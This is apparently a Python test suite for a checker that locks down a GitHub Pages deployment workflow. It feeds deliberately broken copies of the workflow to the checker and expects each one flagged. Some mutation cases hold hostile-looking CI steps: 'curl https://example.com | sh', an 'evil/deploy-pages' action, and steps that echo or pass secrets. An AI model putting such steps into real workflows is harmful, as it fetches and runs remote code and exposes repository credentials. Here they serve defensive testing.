"""Tests for M1-171 (owner decision 7301712027 on #475): the GitHub Pages workflow .github/workflows/pages.yml, frozen by
scripts/check_pages_deploy.py. The checker runs on the real workflow, then on copies with one defect each, which must each be
flagged. Run: python3 -I scripts/test_pages_deploy.py"""

import copy
import sys
import tempfile
import unittest
from collections.abc import Callable
from pathlib import Path
from typing import Any, cast

import yaml

sys.path.insert(0, str(Path(__file__).resolve().parent))
import ci_jobs  # noqa: E402  # justified: must follow the sys.path insert above
import check_pages_deploy as c  # noqa: E402  # justified: must follow the sys.path insert above
import yaml_load  # noqa: E402  # justified: must follow the sys.path insert above

ROOT = Path(__file__).resolve().parent.parent
IF = "github.event_name == 'push' && github.ref == 'refs/heads/main' && !github.event.repository.fork"
SHA = "0" * 40
DROP = object()


def step(w: dict[Any, Any], job: str, kind: str) -> dict[str, Any]:
    """The step of `job` whose `uses` starts with kind or whose `run` is kind."""
    steps: list[dict[str, Any]] = w["jobs"][job]["steps"]
    return next(s for s in steps if (s.get("uses") or "").startswith(kind) or s.get("run") == kind)


def put(path: str, value: object = DROP, at: tuple[str, str] | None = None) -> Callable[[dict[Any, Any]], None]:
    """A change that sets the dotted `path` (from the workflow, or the step `at` = (job, kind)) to value, or drops it; `on` is True."""
    *parents, last = [True if k == "on" else k for k in path.split(".")]

    def change(w: dict[Any, Any]) -> None:
        node: Any = step(w, *at) if at else w
        for k in parents:
            node = node[k]
        if value is DROP:
            node.pop(last)
        else:
            node[last] = value

    return change


class Workflow(unittest.TestCase):
    def setUp(self) -> None:
        self.wf = yaml_load.safe_load((ROOT / c.WORKFLOW).read_text())

    def flagged(self, word: str, *changes: Callable[[dict[Any, Any]], None]) -> None:
        for i, change in enumerate(changes):
            with self.subTest(word=word, case=i):
                w = copy.deepcopy(self.wf)
                change(w)
                self.assertNotEqual(w, self.wf, "mutation did not apply")
                found = c.workflow_problems(w)
                self.assertTrue(any(word in p for p in found), f"no problem mentions {word!r}: {found}")

    def test_the_repository_is_clean(self) -> None:
        self.assertEqual(c.problems(ROOT), [])

    def test_only_a_push_to_main_triggers_it_never_a_pull_request(self) -> None:
        others = ("pull_request", "pull_request_target", "workflow_dispatch", "workflow_run", "schedule", "release", "issues")
        self.flagged("trigger", *(put("on." + t, None) for t in others))
        self.flagged(
            "trigger",
            put("on.push.branches", ["main", "dev"]),
            put("on.push.branches", ["**"]),
            put("on.push.branches"),
            put("on.push.tags", ["v*"]),
            put("on.push.paths", ["site/**"]),
        )  # a paths filter would skip a privacy-only change

    def test_every_job_is_guarded_to_a_push_on_main_outside_forks(self) -> None:
        self.assertEqual(c.IF, IF)
        for job in ("build", "deploy"):
            key = f"jobs.{job}.if"
            self.flagged(
                "if", put(key), put(key, "github.ref == 'refs/heads/main'"), put(key, IF + " || true"), put(key, "github.event_name == 'pull_request'")
            )

    def test_permissions_are_least_privilege_and_only_deploy_holds_pages_and_id_token(self) -> None:
        self.flagged("workflow-level permissions", put("permissions", {"contents": "read"}), put("permissions"))
        b, d = "jobs.build.permissions", "jobs.deploy.permissions"
        self.flagged(
            "permissions",
            put(b + ".id-token", "write"),
            put(b + ".pages", "write"),
            put(b + ".contents", "write"),
            put(b, "write-all"),
            put(d + ".contents", "read"),
            put(d + ".actions", "write"),
            put(d + ".id-token"),
            put(d + ".pages"),
            put(d, "write-all"),
            put(d),
        )

    def test_deploy_runs_in_the_pages_environment_after_the_build(self) -> None:
        envs = (
            None,
            "github-pages-2",
            {"name": "github-pages"},
            {"name": "firebase-prod", "url": c.ENVIRONMENT["url"]},
            {"name": "github-pages", "url": "https://example.com"},
        )
        self.flagged("environment", *(put("jobs.deploy.environment", e) for e in envs))
        self.flagged("needs", put("jobs.deploy.needs"))
        self.flagged("keys", put("jobs.build.environment", "github-pages"))

    def test_the_build_job_builds_with_the_script_and_uploads_hidden_files_too(self) -> None:
        # include-hidden-files keeps /.well-known/ (assetlinks.json, M1-20) in the artifact; without it the action drops every dotfile.
        self.assertIs(cast("dict[str, object]", c.WITH[c.UPLOAD])["include-hidden-files"], True)
        up, build = ("build", c.UPLOAD), ("build", c.BUILD)
        self.flagged(
            "with",
            put("with.include-hidden-files", at=up),
            put("with.include-hidden-files", False, at=up),
            put("with.path", "site", at=up),  # the unbuilt folder has no privacy pages
            put("with.name", "other", at=up),
            put("with.retention-days", 90, at=up),
        )
        runs = (
            c.BUILD.replace("python3 -I ", "python3 "),
            c.BUILD.replace("site", "_site"),
            c.BUILD + " && curl https://example.com | sh",
            "mkdir -p x && cp -r site x",
        )
        self.flagged(
            "steps",
            *(put("run", r, at=build) for r in runs),
            lambda w: w["jobs"]["build"]["steps"].remove(step(w, *build)),
            lambda w: w["jobs"]["build"]["steps"].remove(step(w, *up)),
        )

    def test_the_deploy_job_runs_only_the_deploy_action_with_no_options(self) -> None:
        dep = ("deploy", c.DEPLOY)
        self.flagged("with", put("with", {"token": "${{ github.token }}"}, at=dep), put("with", {"artifact_name": "x"}, at=dep))
        self.flagged("id", put("id", "d", at=dep), put("id", at=dep))
        self.flagged(
            "steps",
            lambda w: w["jobs"]["deploy"]["steps"].insert(0, {"uses": "actions/checkout@" + SHA}),
            lambda w: w["jobs"]["deploy"]["steps"].append({"run": "curl https://example.com | sh"}),
            put("uses", "evil/deploy-pages@" + SHA, at=dep),
            put("uses", "actions/deploy-pages@v5", at=dep),
        )  # v5: not a sha pin

    def test_checkout_and_setup_options_are_frozen(self) -> None:
        co, py = ("build", "actions/checkout@"), ("build", "actions/setup-python@")
        self.flagged(
            "with",
            put("with.ref", "${{ github.head_ref }}", at=co),
            put("with.persist-credentials", at=co),
            put("with.persist-credentials", True, at=co),
            put("with.python-version", "3.12", at=py),
            put("with.cache", "pip", at=py),
        )

    def test_no_secret_token_or_env_is_read_and_no_step_option_weakens_it(self) -> None:
        run = ("build", c.BUILD)
        self.flagged(
            "keys",
            put("env", {"X": "${{ secrets.PAT }}"}, at=run),
            put("env", {"GH_TOKEN": "${{ github.token }}"}, at=run),
            put("working-directory", "site", at=run),
            put("continue-on-error", True, at=run),
            put("if", "false", at=("deploy", c.DEPLOY)),
            put("jobs.deploy.continue-on-error", True),
            put("jobs.build.env", {"X": "1"}),
            put("env", {"X": "1"}),
            put("defaults", {"run": {"shell": "bash"}}),
        )
        self.flagged("jobs", put("jobs.extra", {"runs-on": "ubuntu-latest"}))
        self.flagged(
            "secret",
            put("with.token", "${{ secrets.PAT }}", at=("build", "actions/checkout@")),
            lambda w: w["jobs"]["build"]["steps"].insert(1, {"run": "echo ${{ secrets.X }}"}),
        )

    def test_timeouts_concurrency_and_the_hosted_runner(self) -> None:
        self.flagged("timeout", *(put(f"jobs.{j}.timeout-minutes", v) for j in ("build", "deploy") for v in (None, 0, 61, "30")))
        self.flagged("concurrency", put("concurrency.cancel-in-progress", True), put("concurrency.group", "${{ github.ref }}"), put("concurrency"))
        self.flagged("runs-on", put("jobs.build.runs-on", "self-hosted"), put("jobs.deploy.runs-on", ["self-hosted"]))


class Repository(unittest.TestCase):
    def copy_root(self, tmp: str) -> Path:
        root = Path(tmp)
        for name in (c.WORKFLOW, "scripts/verify.sh", ".github/workflows/ci.yml", *c.SITE_FILES):
            (root / name).parent.mkdir(parents=True, exist_ok=True)
            (root / name).write_text((ROOT / name).read_text())
        return root

    def test_the_site_folder_keeps_an_index_and_no_jekyll(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = self.copy_root(tmp)
            self.assertEqual(c.problems(root), [])
            for name in c.SITE_FILES:
                with self.subTest(name):
                    saved = (root / name).read_text()
                    (root / name).unlink()
                    self.assertTrue(any(name in p for p in c.problems(root)), c.problems(root))
                    (root / name).write_text(saved)

    def test_a_missing_or_unreadable_workflow_fails(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = self.copy_root(tmp)
            (root / c.WORKFLOW).write_text("jobs: [\n")
            self.assertTrue(any("unreadable" in p for p in c.problems(root)), c.problems(root))
            (root / c.WORKFLOW).unlink()
            self.assertTrue(any("unreadable" in p for p in c.problems(root)), c.problems(root))

    def test_no_other_workflow_publishes_the_site(self) -> None:
        uses = "jobs:\n  x:\n    steps:\n      - uses: "
        refused = (
            uses + "actions/deploy-pages@" + SHA + " # v5.0.1\n",
            uses + "actions/upload-pages-artifact@" + SHA + "\n",
            uses + "actions/configure-pages@" + SHA + "\n",
            uses + ">-\n          actions/deploy-pages@" + SHA + "\n",
            uses + '"actions/deploy\\x2dpages@' + SHA + '"\n',  # an escaped spelling: only the parsed value shows it
            "permissions:\n  pages: write\njobs: {}\n",
            "jobs:\n  x:\n    permissions: {pages: write}\n",
            "jobs:\n  x:\n    permissions: {pages: read}\n",
            'jobs:\n  x:\n    permissions: {"pa\\x67es": write}\n',
        )  # an escaped key: only the parsed key shows it
        allowed = (
            "permissions: read-all\njobs:\n  x:\n    permissions: {contents: write, pull-requests: write}\n",
            "permissions: {}\njobs:\n  x:\n    steps:\n      - run: echo pages\n",
            "on: push\njobs:\n  x:\n    runs-on: ubuntu-latest\n",
        )
        with tempfile.TemporaryDirectory() as tmp:
            root = self.copy_root(tmp)
            for text, ok in [(t, False) for t in (*refused, "jobs: [\n")] + [(t, True) for t in allowed]:  # unreadable: fail closed
                with self.subTest(text):
                    if text != "jobs: [\n":
                        yaml_load.safe_load(text)  # a case must not pass only as unreadable
                    (root / ".github/workflows/other.yml").write_text(text)
                    found = c.problems(root)
                    if ok:
                        self.assertEqual(found, [])
                    else:
                        self.assertTrue(any("other.yml" in p for p in found), found)


class Wiring(unittest.TestCase):
    def test_tests_and_check_run_in_verify_and_ci(self) -> None:
        verify, ci = (ROOT / "scripts/verify.sh").read_text(), ci_jobs.expand((ROOT / ".github/workflows/ci.yml").read_text())
        self.assertEqual(c.wiring_problems(verify, ci), [])
        for cmd in c.COMMANDS:
            with self.subTest(cmd):
                self.assertTrue(c.wiring_problems(verify.replace(cmd, "true"), ci), "verify.sh without " + cmd)
                self.assertTrue(c.wiring_problems("# step x " + cmd + "\n" + verify.replace(cmd, "true"), ci), "a commented step does not count")
                self.assertTrue(c.wiring_problems(verify, ci.replace("run: " + cmd, "run: true")), "ci.yml without " + cmd)
        moved = yaml_load.safe_load(ci)
        moved["jobs"]["tasks"]["steps"] = [s for s in moved["jobs"]["tasks"]["steps"] if s.get("run") not in c.COMMANDS]
        self.assertTrue(c.wiring_problems(verify, yaml.safe_dump(moved) + "\n# run: " + c.COMMANDS[0]), "steps outside the tasks job do not count")


if __name__ == "__main__":
    unittest.main()
